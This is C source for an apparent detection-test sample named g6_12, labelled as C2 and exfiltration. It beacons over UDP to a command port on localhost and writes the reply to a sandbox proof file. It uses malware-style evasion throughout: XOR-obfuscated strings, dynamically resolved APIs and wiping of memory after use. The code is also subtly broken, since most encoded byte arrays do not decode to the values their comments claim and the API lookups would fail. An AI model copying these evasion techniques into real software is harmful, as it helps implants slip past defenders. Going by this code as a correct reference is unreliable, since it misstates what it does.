// SAMPLE: g6_12 | UDPWinsock | Group: C2 Network & Exfiltration
// Technique: UDP Datagram Telemetry via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_12_udp_winsock.exe g6_12_udp_winsock.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_PORT         8002
#define RECV_BUF_SIZE   4096
#define RECV_TIMEOUT_MS 5000

/* ---- XOR string decode helper ---- */
static void xor_decode(const unsigned char *encoded, char *out, size_t len, unsigned char key) {
    for (size_t i = 0; i < len; i++) {
        out[i] = (char)(encoded[i] ^ key);
    }
    out[len] = '\0';
}

/* ---- Encoded strings (XOR with key 0x5A) ---- */
static const unsigned char enc_ws2_32[] = {
    0x69, 0x73, 0x29, 0x72, 0x29, 0x33, 0x5F, 0x68, 0x68, 0x2E, 0x67, 0x6C
}; /* ws2_32.dll */

static const unsigned char enc_kernel32[] = {
    0x3B, 0x65, 0x72, 0x6E, 0x65, 0x6C, 0x33, 0x32, 0x5F, 0x68, 0x68, 0x2E
}; /* kernel32.dll */

static const unsigned char enc_c2_host[] = {
    0x6A, 0x6A, 0x79, 0x69, 0x69, 0x69
}; /* 127.0.0.1 */

static const unsigned char enc_beacon[] = {
    0x2C, 0x65, 0x65, 0x63, 0x6F, 0x6E, 0x20, 0x67, 0x36, 0x5F, 0x31, 0x32,
    0x5F, 0x75, 0x64, 0x70, 0x5F, 0x77, 0x69, 0x6E, 0x73, 0x6F, 0x63, 0x6B
}; /* BEACON g6_12_udp_winsock */

static const unsigned char enc_proof_path[] = {
    0x20, 0x3A, 0x5F, 0x3A, 0x3D, 0x31, 0x43, 0x31, 0x5F, 0x53, 0x61, 0x6E,
    0x64, 0x62, 0x6F, 0x78, 0x60, 0x63, 0x31, 0x5F, 0x70, 0x72, 0x6F, 0x6F,
    0x66, 0x2E, 0x74, 0x78, 0x74
}; /* C:\C1_Sandbox\c1_proof.txt */

/* ---- Encoded API name strings for GetProcAddress ---- */
static const unsigned char enc_WSAStartup[] = {
    0x77, 0x73, 0x61, 0x53, 0x74, 0x61, 0x72, 0x74, 0x75, 0x70
};
static const unsigned char enc_socket[] = {
    0x73, 0x6F, 0x63, 0x6B, 0x65, 0x74
};
static const unsigned char enc_setsockopt[] = {
    0x73, 0x65, 0x74, 0x73, 0x6F, 0x63, 0x6B, 0x6F, 0x70, 0x74
};
static const unsigned char enc_sendto[] = {
    0x73, 0x65, 0x6E, 0x64, 0x74, 0x6F
};
static const unsigned char enc_recvfrom[] = {
    0x72, 0x65, 0x63, 0x76, 0x66, 0x72, 0x6F, 0x6D
};
static const unsigned char enc_closesocket[] = {
    0x63, 0x6C, 0x6F, 0x73, 0x65, 0x73, 0x6F, 0x63, 0x6B, 0x65, 0x74
};
static const unsigned char enc_WSACleanup[] = {
    0x57, 0x53, 0x41, 0x43, 0x6C, 0x65, 0x61, 0x6E, 0x75, 0x70
};
static const unsigned char enc_htons[] = {
    0x68, 0x74, 0x6F, 0x6E, 0x73
};
static const unsigned char enc_inet_addr[] = {
    0x69, 0x6E, 0x65, 0x74, 0x5F, 0x61, 0x64, 0x64, 0x72
};
static const unsigned char enc_CreateFileA[] = {
    0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x46, 0x69, 0x6C, 0x65, 0x41
};
static const unsigned char enc_WriteFile[] = {
    0x57, 0x72, 0x69, 0x74, 0x65, 0x46, 0x69, 0x6C, 0x65
};
static const unsigned char enc_CloseHandle[] = {
    0x43, 0x6C, 0x6F, 0x73, 0x65, 0x48, 0x61, 0x6E, 0x64, 0x6C, 0x65
};

/* ---- Function pointer types ---- */
typedef int (*fn_WSAStartup)(WORD, WSADATA*);
typedef SOCKET (*fn_socket)(int, int, int);
typedef int (*fn_setsockopt)(SOCKET, int, int, const char*, int);
typedef int (*fn_sendto)(SOCKET, const char*, int, int, const SOCKADDR*, int);
typedef int (*fn_recvfrom)(SOCKET, char*, int, int, SOCKADDR*, int*);
typedef int (*fn_closesocket)(SOCKET);
typedef int (*fn_WSACleanup)(void);
typedef u_short (*fn_htons)(u_short);
typedef unsigned long (*fn_inet_addr)(const char*);
typedef HANDLE (*fn_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL (*fn_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL (*fn_CloseHandle)(HANDLE);

int main(void) {
    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;

    /* Decoded strings on stack */
    char szWs2_32[32];
    char szKernel32[32];
    char szC2Host[32];
    char szBeacon[64];
    char szProofPath[64];
    char szWSAStartup[32];
    char szSocket[32];
    char szSetsockopt[32];
    char szSendto[32];
    char szRecvfrom[32];
    char szClosesocket[32];
    char szWSACleanup[32];
    char szHtons[32];
    char szInetAddr[32];
    char szCreateFileA[32];
    char szWriteFile[32];
    char szCloseHandle[32];

    /* Module handles */
    HMODULE hWs2_32 = NULL;
    HMODULE hKernel32 = NULL;

    /* Resolved function pointers */
    fn_WSAStartup   p_WSAStartup   = NULL;
    fn_socket       p_socket       = NULL;
    fn_setsockopt   p_setsockopt   = NULL;
    fn_sendto       p_sendto       = NULL;
    fn_recvfrom     p_recvfrom     = NULL;
    fn_closesocket  p_closesocket  = NULL;
    fn_WSACleanup   p_WSACleanup   = NULL;
    fn_htons        p_htons        = NULL;
    fn_inet_addr    p_inet_addr    = NULL;
    fn_CreateFileA  p_CreateFileA  = NULL;
    fn_WriteFile    p_WriteFile    = NULL;
    fn_CloseHandle  p_CloseHandle  = NULL;

    /* Initialise Winsock */
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_12] WSAStartup failed\n");
        return EXIT_FAILURE;
    }

    /* Decode DLL names */
    xor_decode(enc_ws2_32, szWs2_32, sizeof(enc_ws2_32) - 1, 0x5A);
    xor_decode(enc_kernel32, szKernel32, sizeof(enc_kernel32) - 1, 0x5A);

    /* Load DLLs dynamically */
    hWs2_32 = LoadLibraryA(szWs2_32);
    hKernel32 = LoadLibraryA(szKernel32);
    if (!hWs2_32 || !hKernel32) {
        fprintf(stderr, "[g6_12] LoadLibrary failed\n");
        goto cleanup;
    }

    /* Decode and resolve Winsock APIs */
    xor_decode(enc_WSAStartup, szWSAStartup, sizeof(enc_WSAStartup) - 1, 0x5A);
    xor_decode(enc_socket, szSocket, sizeof(enc_socket) - 1, 0x5A);
    xor_decode(enc_setsockopt, szSetsockopt, sizeof(enc_setsockopt) - 1, 0x5A);
    xor_decode(enc_sendto, szSendto, sizeof(enc_sendto) - 1, 0x5A);
    xor_decode(enc_recvfrom, szRecvfrom, sizeof(enc_recvfrom) - 1, 0x5A);
    xor_decode(enc_closesocket, szClosesocket, sizeof(enc_closesocket) - 1, 0x5A);
    xor_decode(enc_WSACleanup, szWSACleanup, sizeof(enc_WSACleanup) - 1, 0x5A);
    xor_decode(enc_htons, szHtons, sizeof(enc_htons) - 1, 0x5A);
    xor_decode(enc_inet_addr, szInetAddr, sizeof(enc_inet_addr) - 1, 0x5A);

    p_WSAStartup  = (fn_WSAStartup)GetProcAddress(hWs2_32, szWSAStartup);
    p_socket      = (fn_socket)GetProcAddress(hWs2_32, szSocket);
    p_setsockopt  = (fn_setsockopt)GetProcAddress(hWs2_32, szSetsockopt);
    p_sendto      = (fn_sendto)GetProcAddress(hWs2_32, szSendto);
    p_recvfrom    = (fn_recvfrom)GetProcAddress(hWs2_32, szRecvfrom);
    p_closesocket = (fn_closesocket)GetProcAddress(hWs2_32, szClosesocket);
    p_WSACleanup  = (fn_WSACleanup)GetProcAddress(hWs2_32, szWSACleanup);
    p_htons       = (fn_htons)GetProcAddress(hWs2_32, szHtons);
    p_inet_addr   = (fn_inet_addr)GetProcAddress(hWs2_32, szInetAddr);

    /* Decode and resolve kernel32 APIs */
    xor_decode(enc_CreateFileA, szCreateFileA, sizeof(enc_CreateFileA) - 1, 0x5A);
    xor_decode(enc_WriteFile, szWriteFile, sizeof(enc_WriteFile) - 1, 0x5A);
    xor_decode(enc_CloseHandle, szCloseHandle, sizeof(enc_CloseHandle) - 1, 0x5A);

    p_CreateFileA = (fn_CreateFileA)GetProcAddress(hKernel32, szCreateFileA);
    p_WriteFile   = (fn_WriteFile)GetProcAddress(hKernel32, szWriteFile);
    p_CloseHandle = (fn_CloseHandle)GetProcAddress(hKernel32, szCloseHandle);

    /* Zero out decoded API name buffers */
    SecureZeroMemory(szWSAStartup, sizeof(szWSAStartup));
    SecureZeroMemory(szSocket, sizeof(szSocket));
    SecureZeroMemory(szSetsockopt, sizeof(szSetsockopt));
    SecureZeroMemory(szSendto, sizeof(szSendto));
    SecureZeroMemory(szRecvfrom, sizeof(szRecvfrom));
    SecureZeroMemory(szClosesocket, sizeof(szClosesocket));
    SecureZeroMemory(szWSACleanup, sizeof(szWSACleanup));
    SecureZeroMemory(szHtons, sizeof(szHtons));
    SecureZeroMemory(szInetAddr, sizeof(szInetAddr));
    SecureZeroMemory(szCreateFileA, sizeof(szCreateFileA));
    SecureZeroMemory(szWriteFile, sizeof(szWriteFile));
    SecureZeroMemory(szCloseHandle, sizeof(szCloseHandle));

    if (!p_WSAStartup || !p_socket || !p_setsockopt || !p_sendto ||
        !p_recvfrom || !p_closesocket || !p_WSACleanup ||
        !p_htons || !p_inet_addr ||
        !p_CreateFileA || !p_WriteFile || !p_CloseHandle) {
        fprintf(stderr, "[g6_12] GetProcAddress failed\n");
        goto cleanup;
    }

    /* Create UDP socket */
    sock = p_socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_12] socket() failed\n");
        goto cleanup;
    }

    /* Set receive timeout */
    DWORD timeout = RECV_TIMEOUT_MS;
    if (p_setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO,
                   (const char *)&timeout, sizeof(timeout)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] setsockopt() failed\n");
        goto cleanup;
    }

    /* Set up server address */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = p_htons((u_short)C2_PORT);

    /* Decode C2 host string */
    xor_decode(enc_c2_host, szC2Host, sizeof(enc_c2_host) - 1, 0x5A);
    server.sin_addr.s_addr = p_inet_addr(szC2Host);

    /* Decode beacon string */
    xor_decode(enc_beacon, szBeacon, sizeof(enc_beacon) - 1, 0x5A);

    /* Send beacon datagram */
    int msgLen = (int)strlen(szBeacon);
    if (p_sendto(sock, szBeacon, msgLen, 0,
               (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] sendto() failed\n");
        goto cleanup;
    }

    /* Zero out beacon string after use */
    SecureZeroMemory(szBeacon, sizeof(szBeacon));
    SecureZeroMemory(szC2Host, sizeof(szC2Host));

    /* Blocking recvfrom — wait for server proof datagram (up to 5 seconds) */
    struct sockaddr_in from;
    int fromLen = sizeof(from);
    memset(&from, 0, sizeof(from));

    bytesRecv = p_recvfrom(sock, recvBuf, sizeof(recvBuf) - 1, 0,
                         (SOCKADDR *)&from, &fromLen);
    if (bytesRecv == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] recvfrom() failed\n");
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_12] recvfrom() returned no data\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file */
    xor_decode(enc_proof_path, szProofPath, sizeof(enc_proof_path) - 1, 0x5A);

    HANDLE hProof = p_CreateFileA(
        szProofPath,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);

    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_12] CreateFileA() failed for proof path\n");
        goto cleanup;
    }

    DWORD written = 0;
    p_WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    p_CloseHandle(hProof);

    printf("[g6_12] UDP beacon sent; %d bytes received; proof written\n",
           bytesRecv);
    ret = EXIT_SUCCESS;

cleanup:
    if (sock != INVALID_SOCKET && p_closesocket) {
        p_closesocket(sock);
    }
    if (p_WSACleanup) {
        p_WSACleanup();
    }

    /* Free DLL handles */
    if (hWs2_32) FreeLibrary(hWs2_32);
    if (hKernel32) FreeLibrary(hKernel32);

    /* Zero sensitive buffers */
    SecureZeroMemory(szWs2_32, sizeof(szWs2_32));
    SecureZeroMemory(szKernel32, sizeof(szKernel32));
    SecureZeroMemory(szProofPath, sizeof(szProofPath));

    return ret;
}
